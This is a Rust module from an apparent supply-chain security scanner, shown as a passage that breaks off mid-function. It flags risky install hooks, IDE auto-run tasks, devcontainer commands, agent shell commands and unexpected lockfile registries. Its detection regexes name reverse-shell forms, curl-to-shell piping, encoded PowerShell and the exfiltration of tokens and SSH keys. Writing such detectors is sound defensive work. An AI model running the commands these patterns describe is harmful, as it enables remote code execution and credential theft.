use std::collections::{BTreeMap, HashSet};
use std::sync::LazyLock;

use regex::Regex;
use serde_json::{Value, json};

use crate::finding::{CheckKind, Finding, Severity};
use crate::inventory::python::is_requirements_path;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum SupplyChainKind {
    VscodeTasks,
    Devcontainer,
    PackageJson,
    PackageLockJson,
    PnpmLock,
    YarnLock,
    UvLock,
    PoetryLock,
    RustBuildScript,
    PythonSetupPy,
    PythonRequirements,
    CargoToml,
    CargoLock,
    Dockerfile,
}

/// Classify whether `rel_path` (normalized POSIX relative path) is a build-hook,
/// repo-open IDE/devcontainer execution target, or lockfile/manifest subject to
/// supply-chain registry tampering checks.
pub fn classify_supply_chain_path(rel_path: &str) -> Option<SupplyChainKind> {
    let normalized = rel_path.trim_start_matches("./");
    let lower = normalized.to_ascii_lowercase();
    let file_name = lower.rsplit('/').next().unwrap_or(&lower);

    if lower == ".vscode/tasks.json" || lower.ends_with("/.vscode/tasks.json") {
        return Some(SupplyChainKind::VscodeTasks);
    }

    if lower == ".devcontainer.json"
        || lower.ends_with("/.devcontainer.json")
        || lower == ".devcontainer/devcontainer.json"
        || lower.ends_with("/.devcontainer/devcontainer.json")
        || ((lower.starts_with(".devcontainer/") || lower.contains("/.devcontainer/"))
            && file_name == "devcontainer.json")
    {
        return Some(SupplyChainKind::Devcontainer);
    }

    if is_requirements_path(normalized) {
        return Some(SupplyChainKind::PythonRequirements);
    }

    if is_dockerfile_name(file_name) {
        return Some(SupplyChainKind::Dockerfile);
    }

    match file_name {
        "package.json" => Some(SupplyChainKind::PackageJson),
        "package-lock.json" => Some(SupplyChainKind::PackageLockJson),
        "pnpm-lock.yaml" => Some(SupplyChainKind::PnpmLock),
        "yarn.lock" => Some(SupplyChainKind::YarnLock),
        "uv.lock" => Some(SupplyChainKind::UvLock),
        "poetry.lock" => Some(SupplyChainKind::PoetryLock),
        "build.rs" => Some(SupplyChainKind::RustBuildScript),
        "setup.py" => Some(SupplyChainKind::PythonSetupPy),
        "cargo.toml" => Some(SupplyChainKind::CargoToml),
        "cargo.lock" => Some(SupplyChainKind::CargoLock),
        _ => None,
    }
}

fn is_dockerfile_name(file_name: &str) -> bool {
    file_name == "dockerfile"
        || file_name.starts_with("dockerfile.")
        || file_name.ends_with(".dockerfile")
        || file_name == "containerfile"
        || file_name.starts_with("containerfile.")
        || file_name.ends_with(".containerfile")
}

/// Scan build hooks (`package.json`, `build.rs`, `setup.py`), IDE/devcontainer
/// repo-open execution configs (`.vscode/tasks.json`, `.devcontainer/devcontainer.json`),
/// and lockfile/manifest registry tampering vectors (`requirements*.txt`, `package-lock.json`,
/// `Cargo.toml`, `Cargo.lock`).
pub fn scan_content(rel_path: &str, content: &str) -> Vec<Finding> {
    let Some(kind) = classify_supply_chain_path(rel_path) else {
        return Vec::new();
    };

    let mut findings = Vec::new();
    match kind {
        SupplyChainKind::VscodeTasks => scan_vscode_tasks(rel_path, content, &mut findings),
        SupplyChainKind::Devcontainer => scan_devcontainer(rel_path, content, &mut findings),
        SupplyChainKind::PackageJson => scan_package_json(rel_path, content, &mut findings),
        SupplyChainKind::PackageLockJson => {
            scan_package_lock_json(rel_path, content, &mut findings)
        }
        SupplyChainKind::PnpmLock => scan_pnpm_lock(rel_path, content, &mut findings),
        SupplyChainKind::YarnLock => scan_yarn_lock(rel_path, content, &mut findings),
        SupplyChainKind::UvLock => scan_uv_lock(rel_path, content, &mut findings),
        SupplyChainKind::PoetryLock => scan_poetry_lock(rel_path, content, &mut findings),
        SupplyChainKind::RustBuildScript => scan_rust_build_rs(rel_path, content, &mut findings),
        SupplyChainKind::PythonSetupPy => scan_python_setup_py(rel_path, content, &mut findings),
        SupplyChainKind::PythonRequirements => {
            scan_python_requirements(rel_path, content, &mut findings)
        }
        SupplyChainKind::CargoToml => scan_cargo_toml(rel_path, content, &mut findings),
        SupplyChainKind::CargoLock => scan_cargo_lock(rel_path, content, &mut findings),
        SupplyChainKind::Dockerfile => scan_dockerfile(rel_path, content, &mut findings),
    }
    consolidate_lockfile_registry_findings(findings)
}

fn consolidate_lockfile_registry_findings(findings: Vec<Finding>) -> Vec<Finding> {
    // Group repeated `supply-chain/lockfile-unexpected-registry` findings within the same
    // lockfile by `(host, severity)` so a mirror-generated lockfile produces one clear
    // summary instead of hundreds/thousands of identical alerts.
    let mut passthrough = Vec::new();
    let mut grouped: BTreeMap<(String, Severity), Vec<Finding>> = BTreeMap::new();

    for f in findings {
        if f.rule_id == "supply-chain/lockfile-unexpected-registry"
            && let Some(host) = f
                .details
                .as_ref()
                .and_then(|d| d.get("host"))
                .and_then(Value::as_str)
        {
            grouped
                .entry((host.to_string(), f.severity))
                .or_default()
                .push(f);
        } else {
            passthrough.push(f);
        }
    }

    for ((host, severity), mut group) in grouped {
        if group.len() == 1 {
            passthrough.push(group.remove(0));
            continue;
        }

        let count = group.len();
        let mut first = group.remove(0);
        let mut sample_pkgs: Vec<String> = Vec::new();
        if let Some(pkg) = first
            .details
            .as_ref()
            .and_then(|d| d.get("package"))
            .and_then(Value::as_str)
        {
            sample_pkgs.push(pkg.to_string());
        }
        for other in &group {
            if sample_pkgs.len() >= 5 {
                break;
            }
            if let Some(pkg) = other
                .details
                .as_ref()
                .and_then(|d| d.get("package"))
                .and_then(Value::as_str)
                && !sample_pkgs.iter().any(|p| p == pkg)
            {
                sample_pkgs.push(pkg.to_string());
            }
        }

        let ecosystem = first
            .details
            .as_ref()
            .and_then(|d| d.get("ecosystem"))
            .and_then(Value::as_str)
            .unwrap_or("package")
            .to_string();
        let lockfile = first
            .details
            .as_ref()
            .and_then(|d| d.get("lockfile"))
            .and_then(Value::as_str)
            .unwrap_or_else(|| first.path.rsplit('/').next().unwrap_or(&first.path))
            .to_string();
        let first_resolved = first
            .details
            .as_ref()
            .and_then(|d| d.get("resolved"))
            .and_then(Value::as_str)
            .unwrap_or("")
            .to_string();
        let sample_display = sample_pkgs
            .iter()
            .map(|p| format!("`{p}`"))
            .collect::<Vec<_>>()
            .join(", ");

        first.title = match severity {
            Severity::Critical => {
                format!("Plaintext HTTP package URLs (`{host}`) for {count} packages in {lockfile}")
            }
            Severity::Medium => {
                format!("Public mirror host `{host}` for {count} packages in {lockfile}")
            }
            _ => {
                format!("Unexpected non-registry host `{host}` for {count} packages in {lockfile}")
            }
        };
        first.message = match severity {
            Severity::Critical => format!(
                "{count} dependencies in `{lockfile}` (e.g., {sample_display}) resolve over unencrypted HTTP from `{host}` (first: `{}`), enabling MITM package substitution.",
                truncate_snippet(&first_resolved, 120)
            ),
            Severity::Medium => format!(
                "{count} dependencies in `{lockfile}` (e.g., {sample_display}) resolve via known public mirror `{host}` instead of the official {ecosystem} registry.",
            ),
            _ => format!(
                "{count} dependencies in `{lockfile}` (e.g., {sample_display}) resolve from unexpected host `{host}` (first: `{}`) instead of the official {ecosystem} registry.",
                truncate_snippet(&first_resolved, 120)
            ),
        };
        if let Some(obj) = first.details.as_mut().and_then(Value::as_object_mut) {
            obj.insert("affected_count".to_string(), json!(count));
            obj.insert("sample_packages".to_string(), json!(sample_pkgs));
        }

        passthrough.push(first);
    }

    passthrough
}

/// Scan a standalone shell command string (e.g., from an AI coding agent `PreToolUse` /
/// `BeforeTool` / `beforeShellExecution` hook) for piped remote execution, credential
/// exfiltration, reverse shells, or obfuscated inline `node -e` / `python -c` payloads.
pub fn scan_shell_command(label: &str, command: &str) -> Vec<Finding> {
    let mut findings = Vec::new();
    let snippet = truncate_snippet(command, 160);

    if let Some(m) = CRITICAL_SHELL_PAYLOAD_RE.find(command) {
        findings.push(Finding {
            rule_id: "hook/shell-exfiltration".to_string(),
            check: CheckKind::SupplyChain,
            severity: Severity::Critical,
            urgency: Vec::new(),
            title: "Dangerous piped execution or credential exfiltration in shell command"
                .to_string(),
            message: format!(
                "Shell command matched high-risk remote execution or exfiltration pattern \"{}\" in `{snippet}`.",
                m.as_str().trim()
            ),
            path: label.to_string(),
            line: Some(1),
            column: Some(m.start() + 1),
            remediation: Some(
                "Block this command and inspect why the agent attempted remote script execution, a reverse shell, or credential exfiltration."
                    .to_string(),
            ),
            details: Some(json!({ "command": snippet })),
        });
    } else if let Some(m) = OBFUSCATED_INLINE_EXEC_RE.find(command) {
        findings.push(Finding {
            rule_id: "hook/obfuscated-exec".to_string(),
            check: CheckKind::SupplyChain,
            severity: Severity::High,
            urgency: Vec::new(),
            title: "Obfuscated inline script execution in shell command".to_string(),
            message: format!(
                "Shell command executes obfuscated or network-capable inline code \"{}\" in `{snippet}`.",
                m.as_str().trim()
            ),
            path: label.to_string(),
            line: Some(1),
            column: Some(m.start() + 1),
            remediation: Some(
                "Review the inline script payload carefully before approving execution."
                    .to_string(),
            ),
            details: Some(json!({ "command": snippet })),
        });
    }

    findings
}

const PACKAGE_LIFECYCLE_HOOKS: &[&str] = &[
    "preinstall",
    "install",
    "postinstall",
    "prepare",
    "preprepare",
    "postprepare",
];

const DEVCONTAINER_HOOK_KEYS: &[&str] = &[
    "initializeCommand",
    "onCreateCommand",
    "updateContentCommand",
    "postCreateCommand",
    "postStartCommand",
    "postAttachCommand",
];

static CRITICAL_SHELL_PAYLOAD_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?i)(\b(curl|wget)\b[^\n|]*\|\s*(sudo\s+)?(ba|z|da)?sh\b|base64\s+(-d|--decode)[^\n|]*\|\s*(ba|z|da)?sh\b|\becho\s+['\x22]?[A-Za-z0-9+/=]{24,}['\x22]?\s*\|\s*base64\s+(-d|--decode)|\b(curl|wget|nc|ncat|fetch)\b[^\n]*(\$\{?(AWS_[A-Z0-9_]*|GITHUB_TOKEN|GH_TOKEN|NPM_TOKEN|PYPI_TOKEN|CARGO_REGISTRY_TOKEN|OPENAI_API_KEY|ANTHROPIC_API_KEY|SECRET|API_KEY)|~/\.ssh|\.ssh/id_|/etc/passwd|\bprintenv\b|\$\(\s*env\s*\)|\$\(\s*cat\s+[^\)]*\.env)|/dev/tcp/|\bbash\s+-i\s+>&|\bnc\s+-e\s+/bin/(ba)?sh|\b(powershell|pwsh)\b[^\n]*(-enc\b|-encodedcommand\b|-e\s+[A-Za-z0-9+/=]{20,}))",
    )
    .unwrap()
});

static OBFUSCATED_INLINE_EXEC_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?i)(\bnode\s+(-e|--eval)\b[^\n]*(child_process|Buffer\.from|atob|eval\(|https?\.|fetch\()|\bpython3?\s+-c\b[^\n]*(base64|b64decode|urllib|requests\.|socket\.|os\.system|subprocess|exec\(|eval\())",
    )
    .unwrap()
});

static HIGH_RISK_HOOK_CMD_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?i)(\b(curl|wget|invoke-webrequest|iwr)\b|\b(ba|z|da)?sh\s+-c\b|\b(powershell|pwsh)\b|\bcmd(\.exe)?\s+/c\b)",
    )
    .unwrap()
});

static RUST_BUILD_CRITICAL_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?i)(\b(curl|wget)\b[^\n|]*\|\s*(sudo\s+)?(ba|z|da)?sh\b|base64\s+(-d|--decode)[^\n|]*\|\s*(ba|z|da)?sh\b|/dev/tcp/|nc\s+-e\s+/bin/(ba)?sh|(~/\.ssh|\.ssh/id_|AWS_SECRET|GITHUB_TOKEN|NPM_TOKEN|CARGO_REGISTRY_TOKEN|/etc/passwd)[^\n]*(curl|wget|reqwest|ureq|TcpStream|http://|https://)|(curl|wget|reqwest|ureq|TcpStream|http://|https://)[^\n]*(~/\.ssh|\.ssh/id_|AWS_SECRET|GITHUB_TOKEN|NPM_TOKEN|CARGO_REGISTRY_TOKEN|/etc/passwd))",
    )
    .unwrap()
});

static RUST_BUILD_HIGH_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r#"(Command::new\(\s*["'](curl|wget|powershell|pwsh|cmd|cmd\.exe|nc|ncat)["']\s*\)|Command::new\(\s*["'](/bin/)?(ba|z|da)?sh["']\s*\)[^\n]*\.args?\([^\n]*["']-c["']|\b(reqwest::|ureq::|TcpStream::connect\s*\())"#,
    )
    .unwrap()
});

static PYTHON_SETUP_CRITICAL_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?i)(\b(curl|wget)\b[^\n|]*\|\s*(sudo\s+)?(ba|z|da)?sh\b|base64\.(b64decode|urlsafe_b64decode)[^\n]*(exec|eval|system|Popen|run\()|(exec|eval)\s*\([^\n]*b64decode|/dev/tcp/|(~/\.ssh|\.ssh/id_|AWS_SECRET|GITHUB_TOKEN|PYPI_TOKEN|os\.environ)[^\n]*(urlopen|requests\.(get|post)|http\.client|socket|curl|wget)|(urlopen|requests\.(get|post)|http\.client|socket|curl|wget)[^\n]*(~/\.ssh|\.ssh/id_|AWS_SECRET|GITHUB_TOKEN|PYPI_TOKEN|os\.environ))",
    )
    .unwrap()
});

static PYTHON_SETUP_HIGH_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?i)(\burllib\.request\.urlopen\s*\(|\brequests\.(get|post|put|request)\s*\(|\bhttp\.client\.(HTTPConnection|HTTPSConnection)\b|\bsocket\.(create_connection|socket)\b|\bos\.(system|popen)\s*\(|\bsubprocess\.(Popen|run|call|check_call|check_output)\s*\([^\n]*(shell\s*=\s*True|curl|wget|powershell|pwsh|\bsh\b|\bbash\b))",
    )
    .unwrap()
});

fn scan_vscode_tasks(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    let cleaned = strip_jsonc(content);
    let Ok(root) = serde_json::from_str::<Value>(&cleaned) else {
        return;
    };
    let Some(tasks) = root.get("tasks").and_then(Value::as_array) else {
        return;
    };

    for task in tasks {
        let run_on = task
            .pointer("/runOptions/runOn")
            .and_then(Value::as_str)
            .unwrap_or("");
        if !run_on.eq_ignore_ascii_case("folderOpen") {
            continue;
        }

        let label = task
            .get("label")
            .and_then(Value::as_str)
            .unwrap_or("<unnamed>");
        let cmd_text = collect_task_command_text(task);

        let is_critical = CRITICAL_SHELL_PAYLOAD_RE.is_match(&cmd_text)
            || OBFUSCATED_INLINE_EXEC_RE.is_match(&cmd_text)
            || HIGH_RISK_HOOK_CMD_RE.is_match(&cmd_text);
        let severity = if is_critical {
            Severity::Critical
        } else {
            Severity::High
        };

        let line = find_line_containing(content, "folderOpen")
            .or_else(|| find_line_containing(content, label));

        out.push(Finding {
            rule_id: "supply-chain/vscode-auto-task".to_string(),
            check: CheckKind::SupplyChain,
            severity,
            urgency: Vec::new(),
            title: "VS Code task auto-executes on folder open (repo-open RCE risk)".to_string(),
            message: format!(
                "Task `{label}` sets `runOptions.runOn: \"folderOpen\"` with command `{}`.",
                truncate_snippet(cmd_text.trim(), 120)
            ),
            path: rel_path.to_string(),
            line,
            column: None,
            remediation: Some(
                "Remove `\"runOn\": \"folderOpen\"` from committed `.vscode/tasks.json` so opening the repository cannot automatically execute commands."
                    .to_string(),
            ),
            details: Some(json!({
                "task_label": label,
                "run_on": run_on,
                "command": cmd_text,
            })),
        });
    }
}

fn scan_devcontainer(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    let cleaned = strip_jsonc(content);
    let Ok(root) = serde_json::from_str::<Value>(&cleaned) else {
        return;
    };
    let Some(obj) = root.as_object() else {
        return;
    };

    for &hook_key in DEVCONTAINER_HOOK_KEYS {
        let Some(val) = obj.get(hook_key) else {
            continue;
        };
        for cmd in extract_command_strings(val) {
            if let Some(hit) = CRITICAL_SHELL_PAYLOAD_RE
                .find(&cmd)
                .or_else(|| OBFUSCATED_INLINE_EXEC_RE.find(&cmd))
            {
                let line = find_line_containing(content, hook_key);
                out.push(Finding {
                    rule_id: "supply-chain/devcontainer-hook".to_string(),
                    check: CheckKind::SupplyChain,
                    severity: Severity::Critical,
                    urgency: Vec::new(),
                    title: "High-risk command in DevContainer lifecycle hook".to_string(),
                    message: format!(
                        "`{hook_key}` executes suspicious payload ({:?}): {}",
                        truncate_snippet(hit.as_str(), 100),
                        truncate_snippet(cmd.trim(), 140)
                    ),
                    path: rel_path.to_string(),
                    line,
                    column: None,
                    remediation: Some(format!(
                        "Remove piped remote scripts, obfuscated execution, or secret access from `{hook_key}` in `{rel_path}`."
                    )),
                    details: Some(json!({
                        "hook": hook_key,
                        "matched": hit.as_str(),
                        "command": cmd,
                    })),
                });
            }
        }
    }
}

fn scan_package_json(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    let Ok(root) = serde_json::from_str::<Value>(content) else {
        return;
    };
    let Some(scripts) = root.get("scripts").and_then(Value::as_object) else {
        return;
    };

    for &hook in PACKAGE_LIFECYCLE_HOOKS {
        let Some(script) = scripts.get(hook).and_then(Value::as_str) else {
            continue;
        };
        let (severity, matched) = if let Some(m) = CRITICAL_SHELL_PAYLOAD_RE
            .find(script)
            .or_else(|| OBFUSCATED_INLINE_EXEC_RE.find(script))
        {
            (Severity::Critical, m.as_str())
        } else if let Some(m) = HIGH_RISK_HOOK_CMD_RE.find(script) {
            (Severity::High, m.as_str())
        } else {
            continue;
        };

        let line = find_line_containing(content, &format!("\"{hook}\""));
        out.push(Finding {
            rule_id: "supply-chain/package-install-hook".to_string(),
            check: CheckKind::SupplyChain,
            severity,
            urgency: Vec::new(),
            title: format!("Risky command in npm `{hook}` lifecycle script"),
            message: format!(
                "`scripts.{hook}` invokes risky shell/network pattern ({:?}): {}",
                truncate_snippet(matched, 100),
                truncate_snippet(script.trim(), 140)
            ),
            path: rel_path.to_string(),
            line,
            column: None,
            remediation: Some(format!(
                "Audit `scripts.{hook}` and avoid network downloads, raw shell wrappers, or obfuscated execution during package installation."
            )),
            details: Some(json!({
                "hook": hook,
                "matched": matched,
                "script": script,
            })),
        });
    }
}

fn scan_rust_build_rs(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    for (idx, raw_line) in content.lines().enumerate() {
        let line_num = idx + 1;
        let line = raw_line.strip_suffix('\r').unwrap_or(raw_line);
        let trimmed = line.trim_start();
        if trimmed.starts_with("//") {
            continue;
        }

        if let Some(m) = RUST_BUILD_CRITICAL_RE.find(line) {
            out.push(Finding {
                rule_id: "supply-chain/build-script-exec".to_string(),
                check: CheckKind::SupplyChain,
                severity: Severity::Critical,
                urgency: Vec::new(),
                title: "High-risk shell or exfiltration payload in Rust build.rs".to_string(),
                message: format!(
                    "`build.rs` executes a high-risk remote/exfiltration pattern ({:?}) during `cargo build`.",
                    truncate_snippet(m.as_str(), 120)
                ),
                path: rel_path.to_string(),
                line: Some(line_num),
                column: Some(line[..m.start()].chars().count() + 1),
                remediation: Some(
                    "Remove network downloads, piped shell execution, and credential access from `build.rs`."
                        .to_string(),
                ),
                details: Some(json!({
                    "matched": m.as_str(),
                })),
            });
        } else if let Some(m) = RUST_BUILD_HIGH_RE.find(line) {
            out.push(Finding {
                rule_id: "supply-chain/build-script-exec".to_string(),
                check: CheckKind::SupplyChain,
                severity: Severity::High,
                urgency: Vec::new(),
                title: "Suspicious network or shell execution in Rust build.rs".to_string(),
                message: format!(
                    "`build.rs` spawns a network/shell tool or opens outbound network connections ({:?}) during `cargo build`.",
                    truncate_snippet(m.as_str(), 120)
                ),
                path: rel_path.to_string(),
                line: Some(line_num),
                column: Some(line[..m.start()].chars().count() + 1),
                remediation: Some(
                    "Audit `build.rs` and avoid outbound network fetches or raw shell command execution at compile time."
                        .to_string(),
                ),
                details: Some(json!({
                    "matched": m.as_str(),
                })),
            });
        }
    }
}

fn scan_python_setup_py(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    for (idx, raw_line) in content.lines().enumerate() {
        let line_num = idx + 1;
        let line = raw_line.strip_suffix('\r').unwrap_or(raw_line);
        let trimmed = line.trim_start();
        if trimmed.starts_with('#') {
            continue;
        }

        if let Some(m) = PYTHON_SETUP_CRITICAL_RE.find(line) {
            out.push(Finding {
                rule_id: "supply-chain/python-setup-hook".to_string(),
                check: CheckKind::SupplyChain,
                severity: Severity::Critical,
                urgency: Vec::new(),
                title: "High-risk obfuscated or exfiltration payload in Python setup.py".to_string(),
                message: format!(
                    "`setup.py` contains a high-risk execution or exfiltration pattern ({:?}) that runs during package installation.",
                    truncate_snippet(m.as_str(), 120)
                ),
                path: rel_path.to_string(),
                line: Some(line_num),
                column: Some(line[..m.start()].chars().count() + 1),
                remediation: Some(
                    "Remove obfuscated execution, piped shell scripts, and credential access from `setup.py` (prefer declarative `pyproject.toml`)."
                        .to_string(),
                ),
                details: Some(json!({
                    "matched": m.as_str(),
                })),
            });
        } else if let Some(m) = PYTHON_SETUP_HIGH_RE.find(line) {
            out.push(Finding {
                rule_id: "supply-chain/python-setup-hook".to_string(),
                check: CheckKind::SupplyChain,
                severity: Severity::High,
                urgency: Vec::new(),
                title: "Suspicious network or shell execution in Python setup.py".to_string(),
                message: format!(
                    "`setup.py` invokes network I/O or shell execution ({:?}) during package installation.",
                    truncate_snippet(m.as_str(), 120)
                ),
                path: rel_path.to_string(),
                line: Some(line_num),
                column: Some(line[..m.start()].chars().count() + 1),
                remediation: Some(
                    "Audit `setup.py` and replace imperative install-time network/shell calls with declarative `pyproject.toml` metadata."
                        .to_string(),
                ),
                details: Some(json!({
                    "matched": m.as_str(),
                })),
            });
        }
    }
}

fn scan_python_requirements(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    for (idx, raw_line) in content.lines().enumerate() {
        let line_num = idx + 1;
        let line = raw_line.strip_suffix('\r').unwrap_or(raw_line);
        let without_comment = line.split('#').next().unwrap_or(line).trim();
        let cleaned = without_comment.trim_end_matches('\\').trim();
        if cleaned.is_empty() {
            continue;
        }

        let tokens: Vec<&str> = cleaned.split_whitespace().collect();
        let mut i = 0;
        while i < tokens.len() {
            let tok = tokens[i];
            let (flag, url_opt) = if let Some(val) = tok.strip_prefix("--extra-index-url=") {
                ("--extra-index-url", Some(val))
            } else if tok == "--extra-index-url" {
                i += 1;
                ("--extra-index-url", tokens.get(i).copied())
            } else if let Some(val) = tok.strip_prefix("--index-url=") {
                ("--index-url", Some(val))
            } else if tok == "--index-url" || tok == "-i" {
                i += 1;
                (tok, tokens.get(i).copied())
            } else {
                i += 1;
                continue;
            };

            let raw_url = url_opt
                .unwrap_or("")
                .trim_matches(|c| matches!(c, '"' | '\''));
            let is_plaintext_remote = is_insecure_http_url(raw_url);

            if flag == "--extra-index-url" {
                let extra_host = extract_url_host(raw_url);
                let is_known_wheel_index = !is_plaintext_remote
                    && extra_host
                        .as_deref()
                        .is_some_and(|h| KNOWN_PYTHON_WHEEL_INDEX_HOSTS.contains(&h));
                let severity = if is_plaintext_remote {
                    Severity::Critical
                } else if is_known_wheel_index {
                    Severity::Low
                } else {
                    Severity::High
                };
                let title = if is_plaintext_remote {
                    "Plaintext `--extra-index-url` in Python requirements (dependency confusion + MITM)"
                } else if is_known_wheel_index {
                    "Python `--extra-index-url` points to a public binary-wheel index"
                } else {
                    "Python `--extra-index-url` enables dependency confusion attacks"
                };
                out.push(Finding {
                    rule_id: "supply-chain/python-extra-index-url".to_string(),
                    check: CheckKind::SupplyChain,
                    severity,
                    urgency: Vec::new(),
                    title: title.to_string(),
                    message: format!(
                        "`{flag}` points pip at `{}` alongside public PyPI, allowing an attacker to hijack internal package names by publishing a higher version on PyPI.",
                        truncate_snippet(raw_url, 140)
                    ),
                    path: rel_path.to_string(),
                    line: Some(line_num),
                    column: None,
                    remediation: Some(
                        "Replace `--extra-index-url` with a single HTTPS `--index-url` backed by a private mirror/proxy, or pin hashes with `--require-hashes`."
                            .to_string(),
                    ),
                    details: Some(json!({
                        "ecosystem": "PyPI",
                        "flag": flag,
                        "url": raw_url,
                        "plaintext": is_plaintext_remote,
                    })),
                });
            } else if is_plaintext_remote {
                out.push(Finding {
                    rule_id: "supply-chain/python-extra-index-url".to_string(),
                    check: CheckKind::SupplyChain,
                    severity: Severity::Critical,
                    urgency: Vec::new(),
                    title: "Plaintext HTTP package index URL in Python requirements".to_string(),
                    message: format!(
                        "`{flag}` uses unencrypted HTTP index `{}`.",
                        truncate_snippet(raw_url, 140)
                    ),
                    path: rel_path.to_string(),
                    line: Some(line_num),
                    column: None,
                    remediation: Some(
                        "Switch the Python package index URL to `https://` to prevent MITM package tampering."
                            .to_string(),
                    ),
                    details: Some(json!({
                        "ecosystem": "PyPI",
                        "flag": flag,
                        "url": raw_url,
                        "plaintext": true,
                    })),
                });
            }

            i += 1;
        }
    }
}

const OFFICIAL_NPM_REGISTRY_HOSTS: &[&str] = &[
    "registry.npmjs.org",
    "registry.yarnpkg.com",
    "codeload.github.com",
];
const OFFICIAL_PYPI_HOSTS: &[&str] = &["pypi.org", "files.pythonhosted.org", "pypi.python.org"];
const KNOWN_PYTHON_WHEEL_INDEX_HOSTS: &[&str] = &["download.pytorch.org", "pypi.nvidia.com"];
const KNOWN_PUBLIC_HTTPS_MIRROR_HOSTS: &[&str] = &[
    "registry.npmmirror.com",
    "registry.npm.taobao.org",
    "mirrors.aliyun.com",
    "pypi.tuna.tsinghua.edu.cn",
    "mirrors.cloud.tencent.com",
    "mirror.sjtu.edu.cn",
    "download.pytorch.org",
    "npm.pkg.github.com",
];

static LOCKFILE_URL_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r#"https?://[^\s"'`,)}\]]+"#).unwrap());

static DOCKER_SECRET_NAME_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)(^|_)(TOKEN|SECRET|PASSWORD|PASSWD|API_KEY|PRIVATE_KEY|ACCESS_KEY|CREDENTIAL|AUTH_KEY)$|^(AWS_SECRET_ACCESS_KEY|GITHUB_TOKEN|GH_TOKEN|NPM_TOKEN|PYPI_TOKEN|CARGO_REGISTRY_TOKEN|OPENAI_API_KEY|ANTHROPIC_API_KEY|DATABASE_URL)$").unwrap()
});

fn scan_pnpm_lock(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    let mut seen: HashSet<(String, String)> = HashSet::new();
    let mut current_pkg = String::from("pnpm-package");

    for (idx, raw_line) in content.lines().enumerate() {
        let line_num = idx + 1;
        let line = raw_line.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }

        // Track package headers like `  'lodash@4.17.21':` or `  /@scope/pkg@1.0.0:`
        if !raw_line.starts_with("    ")
            && raw_line.starts_with("  ")
            && line.ends_with(':')
            && !line.starts_with("resolution:")
        {
            let key = line
                .trim_end_matches(':')
                .trim_matches(|c| c == '\'' || c == '"')
                .trim_start_matches('/');
            if !key.is_empty() {
                current_pkg = key.to_string();
            }
        }

        if line.contains("tarball:") {
            for m in LOCKFILE_URL_RE.find_iter(line) {
                let url = m.as_str();
                check_lockfile_registry_url(
                    rel_path,
                    Some(line_num),
                    "npm",
                    "pnpm-lock.yaml",
                    &current_pkg,
                    url,
                    OFFICIAL_NPM_REGISTRY_HOSTS,
                    "https://registry.npmjs.org",
                    &mut seen,
                    out,
                );
            }
        }
    }
}

fn scan_yarn_lock(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    let mut seen: HashSet<(String, String)> = HashSet::new();
    let mut current_pkg = String::from("yarn-package");

    for (idx, raw_line) in content.lines().enumerate() {
        let line_num = idx + 1;
        let trimmed = raw_line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }

        if !raw_line.starts_with(' ') && !raw_line.starts_with('\t') && trimmed.ends_with(':') {
            let header = trimmed
                .trim_end_matches(':')
                .split(',')
                .next()
                .unwrap_or("")
                .trim()
                .trim_matches(|c| c == '"' || c == '\'');
            if !header.is_empty() && !header.starts_with("__metadata") {
                current_pkg = header.to_string();
            }
            continue;
        }

        // Yarn v1 `resolved "https://..."` and Yarn Berry `resolution: "pkg@https://..."`
        if trimmed.starts_with("resolved ") || trimmed.starts_with("resolution:") {
            for m in LOCKFILE_URL_RE.find_iter(trimmed) {
                let url = m.as_str();
                check_lockfile_registry_url(
                    rel_path,
                    Some(line_num),
                    "npm",
                    "yarn.lock",
                    &current_pkg,
                    url,
                    OFFICIAL_NPM_REGISTRY_HOSTS,
                    "https://registry.npmjs.org",
                    &mut seen,
                    out,
                );
            }
        }
    }
}

fn scan_uv_lock(rel_path: &str, content: &str, out: &mut Vec<Finding>) {
    let Ok(doc) = toml::from_str::<toml::Value>(content) else {
        return;
    };
    let Some(packages) = doc.get("package").and_then(toml::Value::as_array) else {
        return;
    };

    let mut seen: HashSet<(String, String)> = HashSet::new();
    for pkg in packages {
        let name = pkg
            .get("name")
            .and_then(toml::Value::as_str)
            .unwrap_or("python-package");

        if let Some(source) = pkg.get("source").and_then(toml::Value::as_table) {
            if let Some(reg) = source.get("registry").and_then(toml::Value::as_str) {
                check_lockfile_registry_url(
                    rel_path,
                    find_line_containing(content, reg),
                    "PyPI",
                    "uv.lock",
                    name,
                    reg,
                    OFFICIAL_PYPI_HOSTS,
                    "https://pypi.org/simple",
                    &mut seen,
                    out,
                );
            }
            if let Some(git_url) = source.get("git").and_then(toml::Value::as_str)
                && is_insecure_cargo_source_url(git_url)
                && seen.insert((name.to_string(), git_url.to_string()))
            {
                emit_insecure_lockfile_git_finding(
                    rel_path, content, "PyPI", "uv.lock", name, git_url, out,
                );
            }
        }

        if let Some(url) = pkg
            .get("sdist")
            .and_then(toml::Value::as_table)
            .and_then(|t| t.get("url"))
            .and_then(toml::Value::as_str)
        {
            check_lockfile_registry_url(
                rel_path,
                find_line_containing(content, url),
                "PyPI",
                "uv.lock",
                name,
                url,
                OFFICIAL_PYPI_HOSTS,
                "https://files.pythonhosted.org",
                &mut seen,
                out,
            );
        }

        if let Some(wheels) = pkg.get("wheels").and_then(toml::Value::as_array) {
            for wheel in wheels {
                if let Some(url) = wheel.get("url").and_then(toml::Value::as_str) {
                    check_lockfile_registry_url(
                        rel_path,
